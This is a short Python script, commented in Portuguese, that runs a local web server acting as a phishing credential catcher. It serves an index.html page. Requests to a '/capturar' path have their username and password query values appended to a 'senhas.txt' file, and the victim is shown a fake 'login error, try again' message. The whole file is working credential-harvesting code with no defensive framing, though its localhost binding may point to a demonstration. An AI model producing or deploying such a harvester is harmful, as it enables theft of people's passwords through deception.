from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path.startswith("/capturar"):
            query = urlparse(self.path).query
            dados = parse_qs(query)
            usuario = dados.get("usuario", [""])[0]
            senha = dados.get("senha", [""])[0]
            
            with open("senhas.txt", "a") as f:
                f.write(f"Usuário: {usuario} | Senha: {senha}\n")
            
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"<h1>Erro ao logar. Tente novamente.</h1>")
        else:
            with open("index.html", "rb") as f:
                conteudo = f.read()
            self.send_response(200)
            self.end_headers()
            self.wfile.write(conteudo)

HTTPServer(("127.0.0.1", 8081), Handler).serve_forever()
